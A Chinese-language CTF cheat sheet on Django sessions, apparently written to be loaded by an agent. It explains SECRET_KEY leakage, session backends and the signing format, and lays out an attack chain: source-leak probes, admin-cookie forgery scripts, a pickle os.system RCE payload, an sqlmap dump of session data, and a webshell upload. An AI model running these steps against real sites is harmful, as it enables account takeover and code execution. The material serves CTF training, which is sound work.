---
title: "CTF Web - Django Session 与签名机制"
categories: ["web"]
topics:
  - "SECRET_KEY 的用途面与泄露后果"
  - "sessionid 三种后端与 cookie 形态"
  - "django.core.signing 的三段式格式与 salt"
  - "signed_cookies 伪造与 Pickle 反序列化"
  - "DEBUG 泄露、密码重置 token 与 CSRF 关系"
signals:
  - "Cookie `sessionid` 为 32 位小写字母数字，且无 `:` 分隔"
  - "Cookie `sessionid` 形如 `<b64>:<b64>:<b64>`，payload 段以 `.` 开头"
  - "响应头含 `X-Frame-Options: DENY` 与 `Vary: Cookie`"
  - "错误页出现 `DisallowedHost`、`ALLOWED_HOSTS` 或 `Request information`"
  - "500 页显示 `Traceback` 与逐帧 `Local vars` 表"
  - "`/admin/` 302 到 `/admin/login/?next=/admin/`"
  - "静态目录或备份里出现 `settings.py`、`.git/config`、`SECRET_KEY =`"
  - "响应头 `Server: WSGIServer/0.2 CPython/3.11`"
load_when: "目标是 Django/DRF 应用、拿到疑似 SECRET_KEY、需要伪造 session 或判断后端类型时加载本文"
---

# CTF Web - Django Session 与签名机制

> **适用版本**：Django 1.6–5.2；`sessionid` 的 DB/cache/signed_cookies 三种后端；`SECRET_KEY_FALLBACKS` 自 4.1 起
> **最后更新**：2026-12-13
> **覆盖**：SECRET_KEY 用途面、session 后端判定、signing 格式、signed_cookies 伪造、Pickle RCE、DEBUG 泄露
> **参考**：Django Signing 文档、Django Sessions 文档、Django Settings 参考、django/django 仓库

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

Django 的 session 题只有一个核心问题：**SECRET_KEY 是不是可控**，以及**cookie 里存的是引用还是本体**。先把这两件事定下来，后面的伪造才有意义。

- 看到 `sessionid` 是 32 位小写字母数字、无分隔符，说明是 DB 或 cache 后端，cookie 只是主键，伪造需要能写存储。
- 看到 `sessionid` 含两个 `:`、切成三段且都能 Base64 解码，说明是 `signed_cookies` 后端，cookie 就是数据本体，SECRET_KEY 到手即伪造。
- 看到第三段 Base64 解码后是 32 字节，说明签名是 HMAC-SHA256（`django.core.signing` 默认），不是 SHA1。
- 看到 payload 段 Base64 解码后以 `.`（0x2e）开头，说明 `compress=True` 走了 zlib，这是 cookie session 的默认行为。
- 看到响应头 `Vary: Cookie` 且 `X-Frame-Options: DENY`，说明 `SessionMiddleware` 与 `XFrameOptionsMiddleware` 都在默认位置，是标准 Django。
- 看到 `Server: WSGIServer/0.2 CPython/3.x` 或 `gunicorn`，说明 WSGI 栈，`DEBUG` 打开时 traceback 会直接回显。
- 看到错误页含 `DisallowedHost at /`、`Invalid HTTP_HOST header`，说明 `DEBUG=True` 且 `ALLOWED_HOSTS` 未配，攻击面直接扩大。
- 看到 `/admin/` 存在且 302 到登录页，说明 `django.contrib.admin` 启用，session 伪造的目标就是 `_auth_user_id=1`。
- 看到页面或静态资源里有 `csrfmiddlewaretoken` 隐藏域，说明 CSRF 中间件启用，但 token 与 session 是两套机制，别混。
- 看到 `settings.py`、`.env`、`backup.zip`、`.git/` 可下载，说明 SECRET_KEY 大概率泄露，优先取 key 而不是找注入。
- 看到错误页的 `Local vars` 表里出现 `settings`、`SECRET_KEY`、`os.environ`，说明 traceback 直接把 key 打出来了。
- 看到 `Set-Cookie: sessionid=...; HttpOnly; SameSite=Lax`，说明较新版本默认值，`HttpOnly` 不影响伪造（伪造不需要读 JS）。

决策树（看到 X → 立刻做什么）：

1. 看到三段式 `sessionid` → 直接按 `signed_cookies` 处理，拿到 SECRET_KEY 后用 `TimestampSigner` + 相同 salt 重签。
2. 看到 32 位 `sessionid` → 先确认后端是 DB 还是 cache；有 SQLi 就改 `django_session` 表的 `session_data`，没有则找 session 固定或越权。
3. 看到 Pickle 相关报错或 `SESSION_SERIALIZER` 配置 → 立刻测反序列化，`signed_cookies` + pickle 是直接 RCE。
4. 看到 DEBUG 500 页 → 翻 `Local vars` 与 `Settings`，先找 SECRET_KEY、数据库口令，再谈利用。
5. 看到密码重置链接 → 用 SECRET_KEY 重算 `default_token_generator` 的 token，直接接管账号，不必碰 session。
6. 看到只有 `csrftoken` 没有 `sessionid` → 应用可能无状态，认证走 JWT/签名 cookie，转去查自定义签名逻辑。
7. 看到 `.git` 可访问 → 先 `git-dumper` 全量拉源码，`settings.py` 里的 key 比任何注入都短路径。

按序补测（命中即止）：

1. `curl -si http://T/ | grep -i 'set-cookie\\|x-frame\\|vary'` 取 cookie 形态与中间件指纹。
2. `curl -s http://T/admin/ -o /dev/null -w '%{http_code} %{redirect_url}'` 确认 admin 是否启用。
3. `curl -s http://T/__debug__/`、`/nonexistent`、带非法 Host 头，触发 DEBUG 页。
4. `curl -s http://T/static/../settings.py`、`/.git/config`、`/backup.zip` 找源码泄露。
5. 用已知 key 本地跑 `TimestampSigner` 复签，比对签名段是否与服务端一致。

## 核心知识点

### SECRET_KEY 的用途面

- SECRET_KEY 是全局 HMAC 根密钥，`django.core.signing`、session、messages、密码重置、`_auth_user_hash` 全部从它派生。
- 它不是加密密钥，而是签名密钥：泄露意味着「可以伪造任何被签名的东西」，但不等于能解密历史流量。
- Django 启动时若 SECRET_KEY 为空会直接 `ImproperlyConfigured`，所以生产环境一定有值，长度通常 50 字符。
- `startproject` 生成的 key 字符集是 `abcdefghijklmnopqrstuvwxyz0123456789!@#$%^&*(-_=+)`，长度 50；CTF 里的弱 key 常被改成 `secret`、`django-insecure-...`。
- `django-insecure-` 前缀是 3.1 之后脚手架对开发 key 的标记，出现即说明没换过。
- 4.1 起支持 `SECRET_KEY_FALLBACKS` 列表，用于轮换；验签时会依次尝试，等于多把可伪造的钥匙。
- 密码重置 token 由 `default_token_generator` 生成，内部 `hash_value` 用 `salted_hmac` 混入 SECRET_KEY、用户密码、`last_login`、邮箱。
- 用户改密码后 `_auth_user_hash` 变化，旧 session 失效，这是 Django 原生的「改密踢下线」，也是伪造时必须带对的字段。
- `messages` 框架把消息存进 cookie 时同样用 SECRET_KEY 签名，可伪造任意提示文案（存储型 XSS 的跳板）。
- 4.1 之前 CSRF token 的掩码也派生自 SECRET_KEY；4.1 之后改为 cookie 内随机 secret + 掩码，key 泄露不再直接给 CSRF 绕过。

```python
# 用 SECRET_KEY 复现 Django 的签名，验证 key 是否正确
from django.core.signing import TimestampSigner
s = TimestampSigner(key="LEAKED_KEY", salt="django.contrib.sessions.backends.signed_cookies")
token = s.sign("hello")
print(token)          # b64:b64:b64
print(s.unsign(token, max_age=60))
```

### session 后端与 cookie 形态

- 默认 `SESSION_ENGINE = "django.contrib.sessions.backends.db"`，对应表 `django_session`，字段 `session_key`（32 字符主键）、`session_data`、`expire_date`。
- `cache` 后端把数据放缓存，key 仍是 32 字符随机串；`cached_db` 两者都写。
- `signed_cookies` 后端把整个 session 字典签进 cookie，服务端不存任何东西，cookie 体积受 4096 字节限制。
- 32 字符的 `session_key` 由 `get_random_string(32)` 生成，用的是 `secrets` 模块，与 SECRET_KEY 无关，无法预测。
- 三种后端的判定只看 cookie 值：有 `:` 三段是 signed_cookies，纯 32 字符是 db/cache，空值说明未登录。
- `SESSION_COOKIE_NAME` 默认 `sessionid`，`SESSION_COOKIE_AGE` 默认 1209600 秒（两周），`SESSION_EXPIRE_AT_BROWSER_CLOSE` 默认 False。
- `SESSION_SAVE_EVERY_REQUEST=True` 会让每个响应都 `Set-Cookie`，等于每次请求都刷新过期时间，也放大了重放窗口。
- `SESSION_COOKIE_HTTPONLY` 默认 True，`SESSION_COOKIE_SECURE` 默认 False，`SESSION_COOKIE_SAMESITE` 在新版本默认 `Lax`。
- DB 后端的 `session_data` 不是裸 JSON，而是 `base64(json):timestamp:signature`，同样受 SECRET_KEY 保护。
- 也就是说：**DB 后端下知道 SECRET_KEY 仍不能凭 cookie 登录**，必须能写 `django_session` 表（SQLi/任意文件写/缓存投毒）。
- `clear_expired()` 由 `clearsessions` 命令触发，过期行不会自动删，CTF 里常能从残留行读到历史 session。

| 后端 | cookie 值 | 伪造前提 |
| --- | --- | --- |
| db | 32 字符随机串 | 能写 `django_session` 表 |
| cache | 32 字符随机串 | 能写缓存或预测 key |
| signed_cookies | `b64:b64:b64` | 只需 SECRET_KEY |
| file | 32 字符随机串 | 能写 session 文件目录 |

### django.core.signing 的三段式格式

- `dumps(obj, key, salt, compress, serializer)` 返回 `b64(payload) + ":" + b64(timestamp) + ":" + b64(signature)`。
- payload 是序列化后的字节；`compress=True` 时先 zlib 压缩并在前面加一个 `.` 作为标记。
- timestamp 是 Unix 秒，用于 `max_age` 校验；服务端 `unsign` 默认不校验年龄，`loads(..., max_age=...)` 才校验。
- signature 是 `HMAC-SHA256(key = SECRET_KEY, msg = payload_b64 + ":" + timestamp_b64)` 再 Base64，注意参与签名的不是原始字节而是 Base64 文本。
- `salt` 是「用途隔离」字符串，session 用 `django.contrib.sessions.backends.signed_cookies`，`messages` 用 `django.contrib.messages`，密码重置用 `django.contrib.auth.tokens.PasswordResetTokenGenerator`。
- salt 不对会抛 `BadSignature`，所以拿 SECRET_KEY 伪造时必须抄对 salt，这是最常见的失败原因。
- `Signer` 与 `TimestampSigner` 的区别只在于是否带时间戳段；`sign()` 生成的串段数不同，别拿 `Signer` 去解 `TimestampSigner` 的串。
- `signing.loads` 会先 `unsign` 再反序列化，反序列化器由 `serializer` 参数决定，默认 `JSONSerializer`。
- 序列化器可被 `SESSION_SERIALIZER` 覆盖为 `PickleSerializer`，此时 `loads` 直接 `pickle.loads`，控制 payload 即 RCE。
- `max_age` 校验失败抛 `SignatureExpired`，但 Django 的 session 读取用 `SESSION_COOKIE_AGE` 做业务层校验，签名层常常不设年龄。

```python
# 手工拆三段，判断后端与压缩标记
import base64
v = "<sessionid 的值>"
p, t, s = v.split(":")
raw = base64.urlsafe_b64decode(p + "=" * (-len(p) % 4))
print(raw[:1], len(base64.b64decode(s + "==")))  # b'.' 表示压缩；32 表示 SHA256
```

### signed_cookies 伪造与 Pickle 反序列化

- `signed_cookies` 的 `sessionid` 就是签名后的 JSON 字典，字段名固定：`_auth_user_id`、`_auth_user_backend`、`_auth_user_hash`、`_session_expiry`。
- `_auth_user_id` 是用户主键的字符串形式（`"1"`），`_auth_user_backend` 必须是 `django.contrib.auth.backends.ModelBackend` 之一。
- `_auth_user_hash` 由 `user.get_session_auth_hash()` 生成，是密码哈希的 HMAC；不带这个字段会被直接登出（`None != hash` 判定失败），所以伪造前必须先从库里读到 `password` 字段。
- 因此伪造的最短路径是：先读到用户表的 password 字段（SQLi/LFI），再算 hash，最后重签 cookie。
- 若 `SESSION_SERIALIZER` 是 `PickleSerializer`，payload 段是 pickle 字节，可直接用 `__reduce__` 返回 `(os.system, ("id",))`。
- Pickle 路线要求「signed_cookies + PickleSerializer」同时成立；Django 1.6 起默认已是 JSON，所以这多见于老项目或显式配置。
- `compress=True` 时 pickle 也会被 zlib 压缩，构造 payload 要先 `zlib.compress(pickle.dumps(...))` 再前置 `.`。
- 用 `TimestampSigner.sign` 时传入的是「字符串」，pickle 字节要先 `latin-1` 或 `base64` 包装，注意编码不要破坏字节。
- 更稳的做法是直接构造 `signing.dumps`：`dumps(obj, key=KEY, salt=SALT, serializer=PickleSerializer, compress=True)`，让 Django 自己处理编码。
- 伪造成功后用 `curl -b "sessionid=<value>" http://T/admin/` 验证，302 到登录页说明签名通过但用户无效，200 说明成功。

```python
# signed_cookies 伪造：把 user_id 改成 1
from django.core.signing import TimestampSigner
from django.contrib.sessions.serializers import JSONSerializer
import json, base64
KEY = "LEAKED_SECRET_KEY"
SALT = "django.contrib.sessions.backends.signed_cookies"
data = {"_auth_user_id": "1",
        "_auth_user_backend": "django.contrib.auth.backends.ModelBackend",
        "_auth_user_hash": "<从 users 表算出的 hash>"}
payload = base64.b64encode(json.dumps(data).encode())
print(TimestampSigner(key=KEY, salt=SALT).sign(payload.decode()))
```

### DB session 的篡改面

- `django_session.session_data` 的格式与签名 cookie 一致，只是存在表里；知道 SECRET_KEY 且能写表即可投毒。
- 但两者 salt 不同：DB 后端的 `key_salt` 是 `django.contrib.sessions.backends.base.SessionBase`，cookie 后端是 `...backends.signed_cookies`，照抄 cookie 的 salt 去签 DB 数据会直接 `BadSignature`。
- 典型链路：SQL 注入点 → `UPDATE django_session SET session_data='<伪造>' WHERE session_key='<自己的>'` → 用自己 cookie 的 key 读回。
- 也可以不伪造：把自己的 `session_data` 直接改成管理员字典，再把 `session_key` 抄进 cookie，跳过签名校验（因为校验用的是你自己的行）。
- `session_key` 是主键且有索引，`WHERE session_key=` 的注入最容易命中；注意 `expire_date` 必须晚于当前时间，否则 `SessionStore.load` 直接返回空。
- cache 后端的键名是 `django.contrib.sessions.cache<session_key>`，拿到 Redis 写权限即可直接 `SET`。
- `cached_db` 会先查缓存，缓存命中时不查库，投毒后要保证缓存也被写入或过期。
- 如果只能读不能写，DB 里的 `session_data` 仍可离线解出用户名、权限、CSRF 状态，是信息收集的好材料。
- Django 不支持改 `django_session` 表名（只有个别第三方会话库会另建表），别按自造表名去猜。

### DEBUG 泄露、密码重置与 CSRF

- `DEBUG=True` 时 500 页包含完整 traceback、SQL、`Local vars`，任何在视图栈里出现过的变量都会被打出来。
- `SafeExceptionReporterFilter` 会把名字含 `SECRET`、`KEY`、`TOKEN`、`PASSWORD` 的**设置项**打码，但 `Local vars` 里的同名变量不一定被打码。
- 因此「`settings.SECRET_KEY` 被赋给局部变量 `k`」时，traceback 里能看到明文，这是 DEBUG 页最常见的泄露方式。
- `DisallowedHost` 页会回显 `ALLOWED_HOSTS` 与请求的 Host，可用来确认是否 `DEBUG=True`，也是 Host 头注入的入口。
- DEBUG 页还会显示 `Settings` 表（打码后）、已安装 app、中间件顺序、数据库引擎与库名。
- 密码重置 token 由 `PASSWORD_RESET_TIMEOUT`（默认 259200 秒）控制有效期，token 与用户密码哈希绑定，改密即失效。
- 用 SECRET_KEY 伪造重置 token 需要知道用户的 `password`、`last_login`、`email` 与 `is_active`，任意一项错都过不了。
- CSRF token 与 session 是两套：CSRF 校验 cookie 与表单值是否匹配，session 校验身份；伪造 session 后 CSRF 仍会拦 POST。
- 4.1 起 CSRF token 用 cookie 内的随机 secret 做掩码，SECRET_KEY 泄露不再能直接伪造 CSRF，但可以通过伪造 session 拿到合法 token。
- `ALLOWED_HOSTS=['*']` 与 `DEBUG=True` 同时出现是 CTF 常见配置，等于把 traceback 与 Host 注入都打开。

## 攻击链与解题流程

### Step 1 指纹与后端判定

**目的**：确定是 Django、确定 session 后端、确定 DEBUG 状态，三者决定后续所有分支。

**命令**：
```bash
curl -si http://T/ | grep -iE 'set-cookie|server|x-frame|vary'
curl -si -H 'Host: evil.test' http://T/ | head -20
```

**失败分支**：拿不到 `Set-Cookie` 时先访问一个会写 session 的路径（登录页、语言切换）；仍无则说明应用无状态，转查 JWT 或自定义签名 cookie。

### Step 2 找 SECRET_KEY

**目的**：拿到签名根密钥，这是 90% 题目的分水岭。

**命令**：
```bash
curl -s http://T/.git/config && git-dumper http://T/.git/ ./src
curl -s http://T/static/../settings.py
curl -s "http://T/download?f=../backup.zip" -o b.zip && unzip -o b.zip
```

**失败分支**：源码不可得时，从 DEBUG 500 页的 `Local vars` 找；再不行用弱 key 字典跑 HMAC 校验（见工具节），最后一招是 SQLi 读 `django_session` 里的历史数据。

### Step 3 判断 cookie 存的是引用还是本体

**目的**：决定是「伪造签名」还是「投毒存储」，走错方向会浪费大量时间。

**命令**：
```bash
# 数冒号：2 个 = signed_cookies
echo "$SID" | awk -F: '{print NF-1}'
python3 -c "import base64,sys;print(base64.urlsafe_b64decode(sys.argv[1]+'==')[:40])" "${SID%%:*}"
```

**失败分支**：值被 URL 编码或带引号时先 `urllib.parse.unquote`；解不出 Base64 说明不是 Django 的格式，可能被自定义中间件包装过。

### Step 4 构造并投递伪造凭据

**目的**：拿到管理员身份，或在 Pickle 场景下直接执行命令。

**命令**：
```bash
curl -s -b "sessionid=$FORGED" http://T/admin/ -o /dev/null -w '%{http_code}\n'
curl -s -b "sessionid=$FORGED" http://T/admin/auth/user/ | grep -o 'Administrator'
```

**失败分支**：302 回登录页说明签名过但用户不匹配（`_auth_user_hash` 或 id 错）；400 说明 zlib 标记与 `compress` 不一致；500 说明 payload 结构不对，先用 JSON 再换 Pickle。

### Step 5 提权到代码执行或读 flag

**目的**：把「登录管理员」变成「能执行命令/读文件」，这是拿 flag 的最后一步。

**命令**：
```bash
# Pickle 路线：直接命令执行
python3 -c "print(forge_pickle('cat /flag'))"
# 管理员路线：用 admin 的文件上传/模板/数据库导出功能落地
curl -s -b "sessionid=$FORGED" -F "file=@shell.py" http://T/admin/...
```

**失败分支**：admin 无文件功能时，改打「admin 里的模型字段」：把某条记录的字段改成模板路径或命令参数，借业务逻辑触发；都不行则退回 Step 2 找更多源码。

## 常见变体与绕过

- **signed_cookies + JSON**：最常见，伪造只需 key 与 salt；判据是 `sessionid` 三段式、第二段时间戳接近当前。
- **signed_cookies + Pickle**：老项目或显式配置；判据是 payload 段解压后以 `\x80` 开头（pickle 协议头）。
- **DB 后端 + SQLi**：cookie 只有 32 字符；判据是写表后同一 cookie 立即变成目标身份。
- **cache 后端 + Redis 未授权**：直接 `SET` session 键；判据是 `redis-cli keys 'django.contrib.sessions*'` 有回显。
- **密码重置 token 伪造**：不碰 session，直接生成重置链接；判据是 `/<uid>/<token>/` 路径返回 200 而非 400。
- **`SECRET_KEY_FALLBACKS` 轮换**：新旧 key 都能验签；判据是同一 payload 用旧 key 重签仍被接受。
- **弱 key 爆破**：key 是 `secret`、`django-insecure-...`、仓库默认值；判据是字典里某条能复现出完全相同的签名段。
- **session 固定**：登录前后 `session_key` 不变（未调用 `cycle_key`）；判据是登录响应没有新的 `Set-Cookie`。
- **子域 cookie 域过宽**：`Domain=.example.com` 让子域可读写主站 session；判据是子域响应里出现同一 `sessionid`。
- **自定义 serializer**：`SESSION_SERIALIZER` 指向项目内类，可能是 `pickle` 的包装；判据是 payload 段不是合法 JSON 却能解出对象。
- **`_auth_user_hash` 缺失**：部分版本/自定义后端不校验 hash，伪造可省略该字段；判据是去掉字段后仍 200。

## 工具与脚本模板

1. `django-admin startproject x` —— 本地起一个同版本骨架，复现签名/序列化行为。
2. `python manage.py shell` —— 在目标同版本环境里跑 `signing.dumps`，避免手写格式出错。
3. `curl -si -b "sessionid=..." http://T/admin/` —— 逐次验证伪造结果，`-i` 看 `Set-Cookie` 是否被重置。
4. `git-dumper http://T/.git/ ./src` —— 拉取 `.git` 还原源码，`settings.py` 直接给 key。
5. `trufflehog filesystem ./src` —— 扫源码里的高熵字符串与已知 key 模式。
6. `grep -rn "SECRET_KEY\\|SESSION_SERIALIZER\\|SESSION_ENGINE" ./src` —— 一次定位三件套配置。
7. `hashcat -m 1450 hash.txt wordlist.txt` —— 对 HMAC-SHA256 签名做字典爆破（需要已知明文-签名对）。
8. `sqlmap -u "http://T/?id=1" --dbms=sqlite --dump -T django_session` —— 读历史 session。
9. `redis-cli -h T keys 'django.contrib.sessions*'` —— 确认 cache 后端与键名。
10. `python -c "import django;print(django.get_version())"` —— 本地版本对齐，避免 API 差异。
11. `base64 -d` / `python -m base64 -d` —— 拆 payload 段，配合 `zlib` 判断压缩。
12. `flask-unsign` 不适用 Django，别拿它试；用 `django.core.signing` 自写脚本。

```python
# forge_session.py：一条命令完成「拆 cookie → 判后端 → 重签」
# 依赖：django（与目标同大版本）
import sys, base64, json, zlib
from django.core.signing import TimestampSigner
from django.contrib.sessions.serializers import JSONSerializer, PickleSerializer

SALT = "django.contrib.sessions.backends.signed_cookies"

def peek(cookie: str) -> str:
    parts = cookie.split(":")
    raw = base64.urlsafe_b64decode(parts[0] + "=" * (-len(parts[0]) % 4))
    if raw[:1] == b".":
        raw = zlib.decompress(raw[1:])
    return raw[:120].decode("utf-8", "replace")

def forge(key: str, data: dict) -> str:
    payload = base64.b64encode(json.dumps(data).encode()).decode()
    return TimestampSigner(key=key, salt=SALT).sign(payload)

if __name__ == "__main__":
    print("payload head:", peek(sys.argv[2]))
    print(forge(sys.argv[1], {"_auth_user_id": "1",
        "_auth_user_backend": "django.contrib.auth.backends.ModelBackend"}))
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 伪造后 302 回登录页 | `_auth_user_hash` 不匹配 | 从 `auth_user.password` 算 `get_session_auth_hash`，或确认该版本是否校验 |
| `BadSignature` | salt 用错（用了 messages 的 salt） | 抄 `django.contrib.sessions.backends.signed_cookies` |
| cookie 值带 `%3A` | 中间件做了 URL 编码 | 先 `unquote` 再拆段，投递时也按编码后的形式发 |
| DB 后端伪造 cookie 无效 | cookie 只是主键，数据在库里 | 改走写表/写缓存，不要重签 cookie |
| Pickle payload 500 | `compress=True` 却没加 `.` 前缀 | 用 `signing.dumps(..., compress=True)` 让框架处理 |
| 解出的 JSON 是空的 | `SESSION_SERIALIZER` 不是 JSON 或 payload 被截断 | 看 `SESSION_SERIALIZER` 配置；对比 cookie 总长与 4096 上限 |
| DEBUG 页看不到 SECRET_KEY | 设置项被打码 | 找 `Local vars` 里的同名局部变量，或翻源码/备份 |

验证：只有当重签的 cookie 与原 cookie 在「相同 payload + 相同秒级时间戳」下字节一致，才能确认 key 与 salt 都正确。

验证：只有当 `sessionid` 解出的 JSON 含 `_auth_user_id` 且访问 `/admin/` 返回 200，才能判定伪造成功，302 只说明签名通过。

验证：只有当 Pickle payload 解压后以 `\x80` 开头且能 `pickle.loads` 出对象，才能确认序列化器是 Pickle。

验证：只有当 `django_session` 行的 `expire_date` 晚于当前时间，写入的伪造数据才会被读取，否则表现为「写成功但登录失败」。

验证：只有当同一 key 能同时复现 session 签名与密码重置 token，才能断言泄露的是真正的 `SECRET_KEY` 而非某个用途的派生密钥。

## 进阶方向

1. 用 4.0 与 4.2 两个版本各起一个项目，对比 `SECRET_KEY_FALLBACKS` 的验签顺序，确认轮换期旧 key 的有效边界。
2. 构造 `signed_cookies` 的 4096 字节边界用例，测超长 session 是被截断还是直接抛异常，评估能否用体积做 DoS。
3. 在 DEBUG 页的 `Local vars` 上做系统实验：哪些变量名会被 `SafeExceptionReporterFilter` 打码，哪些只是按设置项打码。
4. 对比 4.1 前后 CSRF token 的生成路径，验证「仅泄漏 SECRET_KEY」在 4.1+ 是否还能伪造合法 CSRF。
5. 用 `cached_db` 后端做缓存投毒实验：只写 Redis 不写库，观察请求是否命中缓存、缓存 key 的准确格式。
6. 研究 `SESSION_SERIALIZER` 指向自定义类时的反序列化面，构造一个「看起来是 JSON」实为 pickle 的混合 payload。
7. 在 SQLite 与 PostgreSQL 两种 DB 后端上重复同一注入链，确认 `session_data` 写入时的编码/引号差异。

## 参考来源

- Django 官方文档：Cryptographic signing —— https://docs.djangoproject.com/en/stable/topics/signing/（访问于 2026-12-13）
- Django 官方文档：Sessions —— https://docs.djangoproject.com/en/stable/topics/http/sessions/（访问于 2026-12-13）
- Django 官方文档：Settings 参考（`SECRET_KEY`、`SESSION_*`） —— https://docs.djangoproject.com/en/stable/ref/settings/（访问于 2026-12-13）
- Django 官方文档：认证与 `get_session_auth_hash` —— https://docs.djangoproject.com/en/stable/topics/auth/default/（访问于 2026-12-13）
- Django 部署安全检查清单 —— https://docs.djangoproject.com/en/stable/howto/deployment/checklist/（访问于 2026-12-13）
- django/django 仓库 —— https://github.com/django/django（访问于 2026-12-13）
- django/core/signing.py 源码 —— https://github.com/django/django/blob/main/django/core/signing.py（访问于 2026-12-13）
- OWASP Session 管理备忘 —— https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html（访问于 2026-12-13）
